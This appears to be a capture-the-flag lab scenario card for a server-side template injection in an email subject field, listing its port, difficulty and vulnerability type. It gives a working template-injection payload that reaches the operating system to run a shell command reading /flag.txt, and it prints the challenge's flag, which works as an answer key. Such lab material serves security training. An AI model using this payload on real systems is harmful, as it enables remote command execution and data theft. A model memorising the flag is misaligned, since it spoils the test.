# Scenario 114 — SSTI in email template (subject field)

**Port:** 8114 · **Difficulty:** hard · **Mode:** black-box · **Vuln:** SSTI-EMAIL

POST `subject={{ self.__init__.__globals__['os'].popen('cat /flag.txt').read() }}`.

## Flag
`FLAG{6a2f56a77618f9e279052d2b951af86a}`
